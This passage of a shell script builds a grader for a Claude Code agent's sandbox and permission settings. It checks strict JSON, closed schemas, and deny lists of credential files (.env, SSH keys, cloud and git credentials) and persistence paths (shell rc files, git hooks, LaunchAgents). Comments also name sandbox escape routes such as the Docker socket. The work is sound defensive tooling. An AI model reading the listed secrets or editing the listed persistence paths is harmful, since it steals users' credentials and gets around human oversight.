# _gw_overlay_merged_check <project-dir> <overlay file> -> (kit tree only) the committed default merged with the overlay passes the FULL boundary
# grader (the temp roots come from the default) and the tightness pin. This is the acceptance criterion: the grader passes any template the kit recommends.
_gw_overlay_merged_check() {
  _om_s="$1/.claude/settings.json"
  [ -f "$_om_s" ] || { printf '%s\n' "FAIL: $_om_s missing from a kit tree — there is no default to merge the overlay into"; return 1; }
  _om_m=$(mktemp 2>/dev/null) || { printf '%s\n' "FAIL: overlay: no scratch file could be created, so the default merged with the overlay was NOT graded"; return 1; }
  _om_rc=0
  if ! _gw_merge_json "$_om_s" "$2" > "$_om_m" 2>/dev/null; then
    printf '%s\n' "FAIL: overlay: could not merge $_om_s with $2, so the default merged with the overlay was NOT graded"; _om_rc=1
  else
    _gw_boundary_grade "$_om_m" "the shipped default merged with $SANDBOX_OVERLAY_TEMPLATE" || _om_rc=1
    _gw_tight_check "$_om_s" "$_om_m" || _om_rc=1
  fi
  rm -f "$_om_m"
  return "$_om_rc"
}

# _gw_template_check <project-dir> -> the overlay template, in the kit's own tree (docs/ROADMAP-KIT.md marker): it must exist, parse
# strictly, pass the closed schema, and (kit-source tree only) merged with the default pass the full grader and the tightness pin. An adopter export
# carries the file too and is checked (schema only) when present: their effective local file is graded by _gw_boundary_leg. A tree with neither
# the marker nor the file is N/A. jq is already confirmed present.
_gw_template_check() {
  _tc_f="$1/$SANDBOX_OVERLAY_TEMPLATE"
  if [ ! -f "$_tc_f" ]; then
    if [ -f "$1/docs/ROADMAP-KIT.md" ]; then
      echo "FAIL: $SANDBOX_OVERLAY_TEMPLATE is missing from a kit tree — the optional deny-only sandbox overlay is not shipped"; return 1
    fi
    echo "N/A: $SANDBOX_OVERLAY_TEMPLATE not present (no kit-source marker); the overlay is opt-in"; return 0
  fi
  if ! jq -e . "$_tc_f" >/dev/null 2>&1; then
    echo "FAIL: $SANDBOX_OVERLAY_TEMPLATE is not valid JSON"; return 1
  fi
  _gw_bd_gate "$_tc_f" "$SANDBOX_OVERLAY_TEMPLATE" || return 1
  _tc_rc=0
  _gw_overlay_grade "$_tc_f" "$SANDBOX_OVERLAY_TEMPLATE" full || _tc_rc=1
  if _gw_kitsource "$1"; then
    _gw_overlay_merged_check "$1" "$_tc_f" || _tc_rc=1
  fi
  [ "$_tc_rc" -ne 0 ] || echo "PASS: $SANDBOX_OVERLAY_TEMPLATE holds only denies and tight pins (closed schema)"
  return "$_tc_rc"
}

# ── SWAS-354 (slice 352b, b1): the agent boundary ON by default ──────────────────────────────────────────────
# Design: docs/architecture/2026-10-23-agent-boundary-on-by-default-design.md rev 1.3 (section 3 item 2, 2A-repo; Q16; Q17 = 1b;
# Q18). The default ships as a reviewed PATCH (docs/patches/*.settings.patch): agents never edit settings, the owner applies it.
# Three pieces: the GRADER (_gw_boundary_grade) judges one settings document; the COMMITTED leg (_gw_boundary_leg) grades the shipped
# .claude/settings.json once it makes any boundary claim, so a half-removed boundary is graded, never N/A; the PATCH leg
# (_gw_boundary_patch_leg) holds Q16's binds on a kit tree: the patch touches only .claude/settings.json, applies, its result passes
# the grader, and its sha256 is recorded where a reviewer reads it.
# Path forms are the MEASURED ones: bare **/x and ~/x in the sandbox lists (owner run 3, K1-K11, U1-U4); Read(./**/x) and Read(~/x) in
# permissions (run 2 R26; run 3 K7-K11, U4). Never ./**/x in a sandbox list (run 2 R24) and never Read(/**/x) (run 2 R27): neither binds,
# and a document that carries one reads as protected while it is not. The grader matches a required entry byte for byte, so a case or
# trailing-slash variant is a MISSING entry. It reads the raw text for a duplicate key (jq keeps the last copy, a reviewer reads the first).
# GW_BD_TABLES is the single source of the deny set: read[] = [sandbox denyRead entry, its Read(...) twin], belt[] = [sandbox denyWrite
# entry, its Edit(...) twin], templates[] = the only allowRead names (Q17 = 1b). A directory twin takes the documented /** suffix
# (inferred; the measured forms were a file and a prefix).
GW_BD_TABLES='{
  "read": [
    ["**/.env", "Read(./**/.env)"],
    ["**/.env.*", "Read(./**/.env.*)"],
    ["**/*.pem", "Read(./**/*.pem)"],
    ["**/*.key", "Read(./**/*.key)"],
    ["**/id_rsa*", "Read(./**/id_rsa*)"],
    ["**/secrets/**", "Read(./**/secrets/**)"],
    ["**/secret/**", "Read(./**/secret/**)"],
    ["~/.ssh", "Read(~/.ssh/**)"],
    ["~/.aws", "Read(~/.aws/**)"],
    ["~/.config/gcloud", "Read(~/.config/gcloud/**)"],
    ["~/.azure", "Read(~/.azure/**)"],
    ["~/.kube", "Read(~/.kube/**)"],
    ["~/.docker/config.json", "Read(~/.docker/config.json)"],
    ["~/.netrc", "Read(~/.netrc)"],
    ["~/.git-credentials", "Read(~/.git-credentials)"],
    ["~/.npmrc", "Read(~/.npmrc)"],
    ["~/.pypirc", "Read(~/.pypirc)"],
    ["~/.config/op", "Read(~/.config/op/**)"],
    ["~/.password-store", "Read(~/.password-store/**)"],
    ["~/.gnupg", "Read(~/.gnupg/**)"],
    ["~/.claude/.credentials.json", "Read(~/.claude/.credentials.json)"],
    ["~/.claude.json", "Read(~/.claude.json)"],
    ["~/.claude/settings.json", "Read(~/.claude/settings.json)"],
    ["~/.claude/settings.local.json", "Read(~/.claude/settings.local.json)"],
    ["~/.claude/settings.json.*", "Read(~/.claude/settings.json.*)"],
    ["~/.claude/settings.local.json.*", "Read(~/.claude/settings.local.json.*)"],
    ["~/.sparkwright-canary", "Read(~/.sparkwright-canary/**)"]
  ],
  "belt": [
    ["./.claude/settings.local.json", "Edit(./.claude/settings.local.json)"],
    ["./.git/hooks", "Edit(./.git/hooks/**)"],
    ["./.git/config", "Edit(./.git/config)"],
    ["./.git/modules/*/hooks", "Edit(./.git/modules/*/hooks/**)"],
    ["./.git/modules/*/config", "Edit(./.git/modules/*/config)"],
    ["./.git/config.worktree", "Edit(./.git/config.worktree)"],
    ["./.mcp.json", "Edit(./.mcp.json)"],
    ["./.vscode", "Edit(./.vscode/**)"],
    ["./.idea", "Edit(./.idea/**)"],
    ["**/.envrc", "Edit(./**/.envrc)"],
    ["~/.claude/settings.json", "Edit(~/.claude/settings.json)"],
    ["~/.claude/settings.local.json", "Edit(~/.claude/settings.local.json)"],
    ["~/.claude.json", "Edit(~/.claude.json)"],
    ["~/.claude/hooks", "Edit(~/.claude/hooks/**)"],
    ["~/.claude/agents", "Edit(~/.claude/agents/**)"],
    ["~/.claude/skills", "Edit(~/.claude/skills/**)"],
    ["~/.claude/commands", "Edit(~/.claude/commands/**)"],
    ["~/.claude/CLAUDE.md", "Edit(~/.claude/CLAUDE.md)"],
    ["~/.claude/plugins", "Edit(~/.claude/plugins/**)"],
    ["~/Library/LaunchAgents", "Edit(~/Library/LaunchAgents/**)"],
    ["~/.config/systemd/user", "Edit(~/.config/systemd/user/**)"],
    ["~/.config/autostart", "Edit(~/.config/autostart/**)"],
    ["~/.zshrc", "Edit(~/.zshrc)"],
    ["~/.zshenv", "Edit(~/.zshenv)"],
    ["~/.zprofile", "Edit(~/.zprofile)"],
    ["~/.zlogin", "Edit(~/.zlogin)"],
    ["~/.zlogout", "Edit(~/.zlogout)"],
    ["~/.bashrc", "Edit(~/.bashrc)"],
    ["~/.bash_profile", "Edit(~/.bash_profile)"],
    ["~/.bash_login", "Edit(~/.bash_login)"],
    ["~/.bash_logout", "Edit(~/.bash_logout)"],
    ["~/.profile", "Edit(~/.profile)"],
    ["~/.config/fish", "Edit(~/.config/fish/**)"],
    ["~/.inputrc", "Edit(~/.inputrc)"],
    ["~/.gitconfig", "Edit(~/.gitconfig)"],
    ["~/.config/git", "Edit(~/.config/git/**)"],
    ["~/.ssh", "Edit(~/.ssh/**)"],
    ["~/.config/direnv", "Edit(~/.config/direnv/**)"],
    ["~/.cargo/env", "Edit(~/.cargo/env)"],
    ["~/.cargo/bin", "Edit(~/.cargo/bin/**)"],
    ["~/go/bin", "Edit(~/go/bin/**)"],
    ["~/.rustup/toolchains", "Edit(~/.rustup/toolchains/**)"],
    ["~/.cache/pre-commit", "Edit(~/.cache/pre-commit/**)"],
    ["~/.cache/p10k-*", "Edit(~/.cache/p10k-*)"],
    ["~/.cache/gitstatus", "Edit(~/.cache/gitstatus/**)"]
  ],
  "templates": ["**/.env.example", "**/.env.sample"],
  "write": ["/private/tmp", "/tmp", "/private/var/folders", "/var/folders", "~/.npm", "~/.cache", "~/go", "~/.gradle", "~/.m2", "~/.cargo", "~/.rustup", "~/.nuget", "~/Library/Caches"]
}'

# The grader program: reads one settings document with --argjson t "$GW_BD_TABLES" and prints one line per gap (nothing = a pass). Every
# lookup goes through arr(), and only a DENY list can read as EMPTY there (a missing or wrongly-typed one): that fails closed through its missing required entries.
# Every GRANTING list (allowRead, allowWrite, allowedDomains, permissions.allow and ask) is checked for presence and type by lstbad and FAILS on a non-list.
# The keys of sandbox, sandbox.network, sandbox.filesystem and permissions are CLOSED (unk): an unknown key is a gap.
# Control characters are replaced before a line is printed (an entry from the file must not forge a line).
# CLOSED SCHEMA (Architect steer, round 3): every granting list is judged against a closed grammar, never by "does it contain something bad".
# allowRead = exactly the two templates; allowWrite = exactly $t.write (the temp roots and the named Q13 caches, in the patch spellings, so a
# glob, a ~user, a case variant, a /./ or a trailing slash is simply NOT IN THE LIST); allowedDomains = exact host names; permissions.allow =
# no Read(, Edit( or Write( form at all (the patch has no closed list of such forms, so the rule stays "none"). Types are exact: a list key that
# is present must be a list of strings; the boolean flags are exact booleans. (No apostrophe may appear in the program below: it is shell-quoted.)
GW_BD_JQ='def has_(a; e): any(a[]; . == e);
def unk(o; $a; $l): ((try o catch null) | if type == "object" then (keys_unsorted[] | select(. as $k | has_($a; $k) | not) | "\($l) uses the unknown key \(.) (the schema is closed on KEYS: only the keys the default uses or the grader judges are allowed)") else empty end);
def nonstr(o; k): ((try o catch null) | if type == "object" and has(k) and ((.[k] | type) == "array") then any(.[k][]; type != "string") else false end);
def tybad(o; $l; $k; $w): ((try o catch null) | if type == "object" and has($k) and ((.[$k] | type) as $ty | any($w[]; . == $ty) | not) then "\($l).\($k) has the wrong type (expected \($w | join(" or ")); a PASS or WARN bucket is graded on its type as well as its presence)" else empty end);
def lstbad(o; k): ((try o catch null) | if type == "object" then (has(k) and ((.[k] | type) != "array")) else false end);
def arr(f): ((try f catch null) | if type == "array" then . else [] end);
def sb_of($p):
  (([$p | capture("^Read\\((?<x>.*)\\)$")] | first) // null) as $c
  | if $c == null then []
    else ($c.x) as $x
      | if ($x | startswith("./**/")) then ["**/" + ($x | ltrimstr("./**/"))]
        elif ($x | startswith("~/")) then [$x, ($x | rtrimstr("/**"))]
        else [] end
    end;
def perm_of($e):
  if ($e | startswith("**/")) then ["Read(./" + $e + ")"]
  elif ($e | startswith("~/")) then ["Read(" + $e + ")", "Read(" + $e + "/**)"]
  else [] end;
arr(.permissions.deny) as $pd | arr(.permissions.allow) as $pa | arr(.permissions.ask) as $pk
| arr(.sandbox.filesystem.denyRead) as $dr | arr(.sandbox.filesystem.allowRead) as $ar
| arr(.sandbox.filesystem.denyWrite) as $dw | arr(.sandbox.filesystem.allowWrite) as $aw
| arr(.sandbox.network.allowedDomains) as $ad
| [
    (if (try (.sandbox.enabled == true) catch false) then empty else "sandbox.enabled is not the boolean true (missing, false or a string): the OS layer under the guard is off" end),
    ($t.read[] | select(.[0] as $s | has_($dr; $s) | not) | "denyRead lacks \(.[0])"),
    ($dr[] | select(type != "string") | "denyRead holds a non-string entry \(tojson)"),
    ($dr[] | select(type == "string" and (startswith("./**") or startswith("/**"))) | "denyRead entry \(.) uses a form the sandbox does not bind (./** and /** never bind; a bare **/x or ~/x does)"),
    ($t.read[] | select(.[1] as $p | has_($pd; $p) | not) | "permissions.deny lacks \(.[1])"),
    ($pd[] | select(type == "string" and startswith("Read(/")) | "permissions.deny holds \(.) which does not bind (a Read rule takes Read(./**/x) or Read(~/x), never a leading /)"),
    ($pd[] | select(type == "string" and startswith("Read(")) | select(any(sb_of(.)[]; . as $s | has_($dr; $s)) | not) | "permissions.deny \(.) has no sandbox denyRead twin"),
    ($dr[] | select(type == "string" and ((startswith("./**") or startswith("/**")) | not)) | select(any(perm_of(.)[]; . as $p | has_($pd; $p)) | not) | "denyRead entry \(.) has no Read(...) twin in permissions.deny"),
    ($ar[] | select(. as $x | any($t.templates[]; . == $x) | not) | "allowRead holds \(tojson), beyond the two template names"),
    ($t.templates[] | select(. as $x | has_($ar; $x) | not) | "~INFO allowRead lacks the carve-out \(.) (stricter than the default: the shell cannot read that template)"),
    ($pa[] | select(type == "string" and startswith("Read(")) | "permissions.allow holds a Read(...) rule (\(.)): a permission allow never overrides a deny (Q18); templates are read through the sandbox allowRead only"),
    (if has_($pd; "WebFetch") then empty else "permissions.deny lacks the bare WebFetch deny (2a)" end),
    ($pk[] | select(type == "string" and startswith("WebFetch")) | "WebFetch is in permissions.ask (\(.)): the tool is denied, not asked"),
    ($pa[] | select(type == "string" and startswith("WebFetch")) | "WebFetch is in permissions.allow (\(.)): an allow-list never bound WebFetch, only the bare deny does"),
    (if has_($pa; "WebSearch") then empty else "~INFO WebSearch is not allowed (permissions.allow lacks WebSearch; the default allows it, design rev 1.3 line 22, an Architect note): stricter, not a bypass" end),
    (if has_($pd; "WebSearch") then "~INFO WebSearch is in permissions.deny (the default allows it; stricter, not a bypass)" else empty end),
    (if (try (.sandbox.network.allowLocalBinding == false) catch false) then empty else "sandbox.network.allowLocalBinding is not false (no loopback-only form exists, run 3 L2/L3; a UI stack opts in by a declared part)" end),
    (if (try (.sandbox.network.allowUnixSockets == []) catch false) then empty else "sandbox.network.allowUnixSockets is not an empty list (the Docker socket is a full sandbox escape, Q4)" end),
    (if (try (.sandbox.network.allowedDomains | type == "array") catch false) then empty else "sandbox.network.allowedDomains is not a list" end),
    ($ad[] | select((type != "string") or ((test("^[a-z0-9]([a-z0-9-]*[a-z0-9])?(\\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)+$") and test("\\.[a-z0-9-]*[a-z][a-z0-9-]*$")) | not)) | "allowedDomains entry \(tojson) is not an exact host name (no wildcard, scheme, port or IP literal: the final label must contain a letter)"),
    (if (try (.sandbox.network | has("strictAllowlist")) catch false) then "~WARN sandbox.network.strictAllowlist in a project file is ineffective (docs-stated: Claude Code ignores it at project scope); set it at user scope (Q14). Not a failure: preflight keeps saying egress: NOT ENFORCED" else empty end),
    ($aw[] | select(. as $x | any($t.write[]; . == $x) | not) | "allowWrite holds \(tojson), which is not in the closed list (the temp roots and the named Q13 caches, in the patch spellings: no home directory, parent of it, glob, ~user, case variant, .. or /./)"),
    (if nonstr(.sandbox.filesystem; "denyWrite") then "sandbox.filesystem.denyWrite holds a non-string member (every boundary list is a list of strings)" else empty end),
    (if nonstr(.permissions; "deny") then "permissions.deny holds a non-string member (every boundary list is a list of strings)" else empty end),
    (if nonstr(.permissions; "allow") then "permissions.allow holds a non-string member (every boundary list is a list of strings)" else empty end),
    (if nonstr(.permissions; "ask") then "permissions.ask holds a non-string member (every boundary list is a list of strings)" else empty end),
    (if (try (.sandbox | type == "object" and has("enableWeakerNestedSandbox") and (.enableWeakerNestedSandbox != false)) catch false) then "sandbox.enableWeakerNestedSandbox is true, or present and not the boolean false" else empty end),
    (if (try (.sandbox.network | type == "object" and has("allowAllUnixSockets") and (.allowAllUnixSockets != false)) catch false) then "sandbox.network.allowAllUnixSockets is true, or present and not the boolean false" else empty end),
    (if (try (.sandbox | type == "object" and has("autoAllowBashIfSandboxed") and (.autoAllowBashIfSandboxed != false)) catch false) then "sandbox.autoAllowBashIfSandboxed is true, or present and not the boolean false" else empty end),
    ($pa[] | select(type == "string" and (startswith("Edit(") or startswith("Write("))) | "permissions.allow holds an Edit(...) or Write(...) rule (\(.)): the patch has no closed list of such forms, so none is allowed"),
    (if lstbad(.sandbox.filesystem; "allowRead") then "sandbox.filesystem.allowRead is present but not a list (a granting list that would otherwise read as empty)" else empty end),
    (if lstbad(.sandbox.filesystem; "allowWrite") then "sandbox.filesystem.allowWrite is present but not a list (a granting list that would otherwise read as empty)" else empty end),
    (if lstbad(.permissions; "allow") then "permissions.allow is present but not a list (a granting list that would otherwise read as empty)" else empty end),
    (if lstbad(.permissions; "ask") then "permissions.ask is present but not a list (it would otherwise read as empty)" else empty end),
    (if lstbad(.sandbox.network; "allowedDomains") then "sandbox.network.allowedDomains is present but not a list (a granting list that would otherwise read as empty)" else empty end),
    (if (try (.sandbox | type == "object" and has("excludedCommands") and (.excludedCommands != [])) catch false) then "sandbox.excludedCommands must be absent or exactly [] (those commands run outside the sandbox; an empty string, an object or null is not an empty list)" else empty end),
    unk(.sandbox; ["enabled", "autoAllowBashIfSandboxed", "allowUnsandboxedCommands", "excludedCommands", "enableWeakerNestedSandbox", "enableWeakerNetworkIsolation", "network", "filesystem", "failIfUnavailable", "ignoreViolations", "allowNestedUserNamespaces", "allowAppleEvents", "bwrapPath", "socatPath", "ripgrep", "credentials"]; "sandbox"),
    unk(.sandbox.network; ["allowedDomains", "allowLocalBinding", "allowUnixSockets", "allowAllUnixSockets", "strictAllowlist", "deniedDomains", "allowMachLookup", "allowManagedDomainsOnly", "httpProxyPort", "socksProxyPort", "tlsTerminate"]; "sandbox.network"),
    unk(.sandbox.filesystem; ["allowWrite", "denyWrite", "denyRead", "allowRead", "allowManagedReadPathsOnly", "disabled"]; "sandbox.filesystem"),
    unk(.permissions; ["allow", "ask", "deny", "defaultMode", "additionalDirectories", "disableBypassPermissionsMode", "blockReadsOutsideWorkingDirectories", "disableAutoMode"]; "permissions"),
    unk(.sandbox.credentials; ["files", "envVars", "allowPlaintextInject", "awsPairs", "sigv4", "injectHosts"]; "sandbox.credentials"),
    (if (try (.sandbox | type == "object" and has("failIfUnavailable") and (.failIfUnavailable != true)) catch false) then "sandbox.failIfUnavailable is present and not the boolean true (the sandbox must refuse to start without its OS layer, never run unsandboxed)" else empty end),
    (if (try (.sandbox | type == "object" and has("allowNestedUserNamespaces") and (.allowNestedUserNamespaces != false)) catch false) then "sandbox.allowNestedUserNamespaces is true, or present and not the boolean false" else empty end),
    (if (try (.sandbox | type == "object" and has("allowAppleEvents") and (.allowAppleEvents != false)) catch false) then "sandbox.allowAppleEvents is true, or present and not the boolean false (Apple Events script other apps from inside the sandbox)" else empty end),
    ((try .sandbox catch null) | if type == "object" then (("bwrapPath", "socatPath", "ripgrep") as $k | select(has($k)) | "sandbox.\($k) is set in a project or local file (a binary-path override is managed or user scope only)") else empty end),
    (if (try (.sandbox.credentials | type == "object" and has("allowPlaintextInject") and (.allowPlaintextInject != false)) catch false) then "sandbox.credentials.allowPlaintextInject is true, or present and not the boolean false" else empty end),
    ((try .sandbox.credentials catch null) | if type == "object" then (("awsPairs", "injectHosts") as $k | select(has($k)) | "~WARN sandbox.credentials.\($k) is set (the proxy sends a real credential to those hosts; honored only from user or managed settings, so inert in a project file, a human reads it)") else empty end),
    ((try .sandbox.credentials catch null) | if type == "object" then (("files", "envVars") as $k | select(has($k)) | .[$k] | (if type == "array" then .[] elif type == "object" then .[] else empty end) | select(((type == "object") and has("mode") and (.mode == "deny" or .mode == "mask")) | not) | "sandbox.credentials.\($k) holds an entry whose mode is not deny or mask (an entry must be an object carrying that mode)") else empty end),
    tybad(.sandbox; "sandbox"; "ignoreViolations"; ["object"]),
    tybad(.sandbox; "sandbox"; "credentials"; ["object"]),
    tybad(.sandbox.credentials; "sandbox.credentials"; "files"; ["array", "object"]),
    tybad(.sandbox.credentials; "sandbox.credentials"; "envVars"; ["array", "object"]),
    tybad(.sandbox.credentials; "sandbox.credentials"; "sigv4"; ["array", "object"]),
    tybad(.sandbox.network; "sandbox.network"; "deniedDomains"; ["array"]),
    (if nonstr(.sandbox.network; "deniedDomains") then "sandbox.network.deniedDomains holds a non-string member (every boundary list is a list of strings)" else empty end),
    tybad(.sandbox.network; "sandbox.network"; "allowManagedDomainsOnly"; ["boolean"]),
    tybad(.sandbox.filesystem; "sandbox.filesystem"; "allowManagedReadPathsOnly"; ["boolean"]),
    tybad(.permissions; "permissions"; "disableBypassPermissionsMode"; ["string"]),
    tybad(.permissions; "permissions"; "blockReadsOutsideWorkingDirectories"; ["boolean"]),
    tybad(.permissions; "permissions"; "disableAutoMode"; ["string", "boolean"]),
    tybad(.permissions; "permissions"; "additionalDirectories"; ["array"]),
    ((try .sandbox.network catch null) | if type == "object" then (("httpProxyPort", "socksProxyPort") as $k | select(has($k)) | "sandbox.network.\($k) is set (documented: it stops Claude Code applying its domain lists)") else empty end),
    (if (try (.sandbox.network | type == "object" and has("tlsTerminate")) catch false) then "sandbox.network.tlsTerminate is set in a project or local file (TLS termination is managed or user scope only)" else empty end),
    (if (try (.sandbox.network | type == "object" and has("allowMachLookup") and (.allowMachLookup != [])) catch false) then "sandbox.network.allowMachLookup is not empty (a Mach service is a path out of the sandbox)" else empty end),
    (if (try (.sandbox.filesystem | type == "object" and has("disabled") and (.disabled != false)) catch false) then "sandbox.filesystem.disabled is true, or present and not the boolean false (the filesystem layer is off)" else empty end),
    (if (try (.permissions | type == "object" and has("defaultMode") and ((.defaultMode | IN("default", "acceptEdits", "plan", "auto", "dontAsk", "manual")) | not)) catch false) then "permissions.defaultMode is bypassPermissions or not a documented mode (default, acceptEdits, plan, auto, dontAsk, manual): bypass turns the permission layer off" else empty end),
    (if (try (.permissions | type == "object" and has("additionalDirectories") and (.additionalDirectories != [])) catch false) then "permissions.additionalDirectories is not empty: additionalDirectories widens the Edit/Write tools reach outside the sandbox; set it in your user settings, a personal choice" else empty end),
    (if nonstr(.permissions; "additionalDirectories") then "permissions.additionalDirectories holds a non-string member (every boundary list is a list of strings)" else empty end),
    (if (try (.permissions | type == "object" and .defaultMode == "auto") catch false) then "~WARN permissions.defaultMode is auto (the classifier decides what to approve; a human reads it)" else empty end),
    tybad(.sandbox.network; "sandbox.network"; "strictAllowlist"; ["boolean"]),
    tybad(.sandbox.credentials; "sandbox.credentials"; "awsPairs"; ["array", "object"]),
    tybad(.sandbox.credentials; "sandbox.credentials"; "injectHosts"; ["array", "object"]),
    ($t.belt[] | select(.[0] as $s | has_($dw; $s) | not) | "denyWrite lacks belt entry \(.[0])"),
    ($t.belt[] | select(.[1] as $p | has_($pd; $p) | not) | "permissions.deny lacks Edit twin \(.[1]) of denyWrite entry \(.[0])"),
    (if (try (.sandbox | type == "object" and has("enableWeakerNetworkIsolation") and (.enableWeakerNetworkIsolation != false)) catch false) then "sandbox.enableWeakerNetworkIsolation is true, or present and not the boolean false (the weaker isolation reopens a path around the proxy)" else empty end)
  ] | .[] | gsub("[[:cntrl:]]"; "?")'

# Duplicate keys, read from the raw text through jq's stream (the streaming parser does not de-duplicate). A leaf event is always a new
# key occurrence; a container that was closed and then entered again by the same key is a repeat.
GW_BD_DUPJQ='reduce inputs as $e ({seen: {}, closed: {}, prev: [], dup: false};
  $e[0] as $p |
  if ($e | length) == 1 then
    (if ($p | length) == 1 then . else .closed[($p[0:($p | length) - 1] | tojson)] = true end)
  else
    reduce range(0; $p | length) as $i (.;
      ($p[0:$i + 1]) as $pre | ($pre | tojson) as $k |
      if ($i != (($p | length) - 1)) and (.prev[0:$i + 1] == $pre) and ((.closed[$k] // false) | not) then .
      elif .seen[$k] then .dup = true
      else .seen[$k] = true | .closed[$k] = false
      end)
    | .prev = $p
    | if (($e[1] | type) == "object") or (($e[1] | type) == "array") then .closed[($p | tojson)] = true else . end
  end) | .dup'

# _gw_bd_dupkeys <file> -> 0 iff no object in the raw text repeats a key (an unreadable file is NOT clean).
_gw_bd_dupkeys() {
  _dk=$(jq -n --stream "$GW_BD_DUPJQ" "$1" 2>/dev/null) || return 1
  [ "$_dk" = false ]
}

# _gw_bd_strict <file> -> 0 iff the text is STRICT JSON where jq is laxer than JSON.parse (the parser Claude Code reads settings with). jq accepts a
# leading BOM, the literals nan / NaN / Infinity, and the numbers 01, .5 and +1; JSON.parse refuses all of them, so a settings file carrying one
# would pass this grader and be unparseable to Claude Code, which would then apply none of it. Strings are removed first, so a value such as
# "nan" is not a literal; CR is blanked so CRLF files pass. (jq is STRICTER than JSON.parse on comments, trailing commas, single quotes and raw
# control characters: those fail "not valid JSON" here, the safe direction.)
_gw_bd_strict() {
  # Any byte below 0x20 other than tab, LF and CR (a NUL included) is refused before awk reads the file: BSD awk truncates a record at NUL, so a
  # leading or trailing NUL would otherwise hide the rest of the text from the token check, while jq reads past it.
  [ "$(LC_ALL=C tr -d '\011\012\015\040-\377' < "$1" 2>/dev/null | wc -c | tr -d ' ')" = 0 ] || return 1
  [ "$(head -c 3 "$1" 2>/dev/null | od -An -tx1 | tr -d ' \n')" != efbbbf ] || return 1
  awk '{ gsub(/\r/, " "); gsub(/"([^"\\]|\\.)*"/, ""); gsub(/[][{},:]/, " ")
         for (i = 1; i <= NF; i++) { t = $i
           if (t == "true" || t == "false" || t == "null") continue
           if (t ~ /^-?(0|[1-9][0-9]*)(\.[0-9]+)?([eE][+-]?[0-9]+)?$/) continue
           bad = 1 } }
       END { exit bad }' "$1" 2>/dev/null
}

# _gw_bd_gate <file> <label> -> THE ONE STRICT-PARSE GATE (Architect steer, round 3): 0 iff the text is exactly one STRICT JSON document with
# no control byte, no BOM, no NaN / Infinity / non-RFC number, no duplicate key (compared decoded) and none of the keys __proto__, constructor and
# prototype. Anything non-standard FAILs here, before any grading, so every later test reads a document Claude Code's parser reads the same way.
_gw_bd_gate() {
  _gt_f="$1"; _gt_l="$2"
  jq -e . "$_gt_f" >/dev/null 2>&1 || { printf '%s\n' "FAIL: boundary: $_gt_l is not valid JSON [in $_gt_l]"; return 1; }
  _gt_docs=$(jq -n '[inputs] | length' "$_gt_f" 2>/dev/null) || _gt_docs=0
  [ "$_gt_docs" = 1 ] || { printf '%s\n' "FAIL: boundary: $_gt_l holds more than one JSON document (exactly one is read, and a reader sees only the first) [in $_gt_l]"; return 1; }
  _gw_bd_strict "$_gt_f" || { printf '%s\n' "FAIL: boundary: $_gt_l is not strict JSON (a control byte such as NUL, a BOM, or a NaN, Infinity, leading-zero, .5 or +1 number: jq reads it but JSON.parse refuses it, so Claude Code could not parse the file and would apply none of it) [in $_gt_l]"; return 1; }
  _gw_bd_dupkeys "$_gt_f" || { printf '%s\n' "FAIL: boundary: $_gt_l has a duplicate JSON key (jq and Claude Code keep the last copy, a reader sees the first) [in $_gt_l]"; return 1; }
  jq -e '[.. | objects | keys_unsorted[] | select(. == "__proto__" or . == "constructor" or . == "prototype")] | length == 0' "$_gt_f" >/dev/null 2>&1 \
    || { printf '%s\n' "FAIL: boundary: $_gt_l uses the key __proto__, constructor or prototype (a prototype-pollution name: refused anywhere in the settings) [in $_gt_l]"; return 1; }
  return 0
}

# _gw_bd_claims <file> -> 0 iff the document makes ANY boundary claim (a read-deny or template carve-out in the sandbox, a Read(...) rule,
# or the WebFetch deny). Only a document with none is "not yet applied"; one with some is graded, so removing the sandbox block while the
# Read rules stay does not read as N/A. A document jq cannot evaluate counts as a claim (the grader then says why).
_gw_bd_claims() {
  _bc=0
  # More than one JSON document: jq -e judges only the LAST, so a trailing {} would read as "no claim". It counts as a claim; the grader refuses it.
  _gw_bd_gate "$1" "the document" >/dev/null 2>&1 || return 0
  jq -e '(try ((.sandbox.filesystem.denyRead // []) | length != 0) catch true)
    or (try ((.sandbox.filesystem.allowRead // []) | length != 0) catch true)
    or (try (any((.permissions.deny // [])[]; type == "string" and (startswith("Read(") or . == "WebFetch"))) catch true)
    or (try (any((.permissions.allow // [])[]; type == "string" and startswith("Read("))) catch true)' "$1" >/dev/null 2>&1 || _bc=$?
  [ "$_bc" -ne 1 ]
}

# _gw_lb_since <project-dir> -> prints the date of a local-bind declaration and returns 0; returns 1 when none is read (SWAS-945, D-241119-1). The reader is preflight's own, run on the project:
# the committed copy on origin's default branch, never the working tree (D-241023-2 item 4 required (b)), with its UNVERIFIED and UNTRUSTED states, so only a declaration it reads as declared counts.
# The test seams are live only under --selftest-e2e (FLAG-NOT-ENV: _GW_E2E is set from that flag, never from the environment).
_gw_lb_since() {
  _ls_pf=$(CDPATH='' cd -- "$(dirname -- "$0")/../scripts" 2>/dev/null && pwd) || return 1
  _ls_pf="$_ls_pf/preflight.sh"
  [ -f "$_ls_pf" ] || return 1
  if [ "${_GW_E2E:-0}" -eq 1 ]; then
    _ls_o=$(cd "$1" && env -u CI -u GITHUB_ACTIONS -u SANDBOX_RUNTIME PREFLIGHT_SANDBOX_USER=/nonexistent-user PREFLIGHT_SANDBOX_MANAGED=/nonexistent-managed PREFLIGHT_SANDBOX_OS=Darwin PREFLIGHT_SANDBOX_TOOLS=sandbox-exec PREFLIGHT_SANDBOX_BWRAP_OK=1 sh "$_ls_pf" --selftest-e2e --boundary-only --boundary-advisory 2>/dev/null </dev/null) || _ls_o=""   # MUT-LBWT
  else
    _ls_o=$(cd "$1" && sh "$_ls_pf" --boundary-only --boundary-advisory 2>/dev/null </dev/null) || _ls_o=""   # MUT-LBWT
  fi
  _ls_d=$(printf '%s\n' "$_ls_o" | sed -n 's/^  WARN local-bind: ON .*(granted \([0-9][0-9-]*\), declared in .*$/\1/p' | head -n 1)
  case "$_ls_d" in
    20[0-9][0-9]-[01][0-9]-[0-3][0-9]) printf '%s\n' "$_ls_d"; return 0 ;;
  esac
  return 1
}

# _gw_boundary_grade <settings file> <label> [<local-bind date>] -> PASS/FAIL lines, every one naming the file or scope it graded; returns 1 on any gap. jq is already confirmed present by the caller.
# The third argument is the date of a DECLARED local-bind grant (the merged-local leg only, from _gw_lb_since): a document whose allowLocalBinding is true then reads as the declared WARN instead of the FAIL.
_gw_boundary_grade() {
  _bg_f="$1"; _bg_l="$2"; _bg_rc=0; _bg_lb="${3:-}"; _bg_lbt="no loopback bind"
  _gw_bd_gate "$_bg_f" "$_bg_l" || return 1
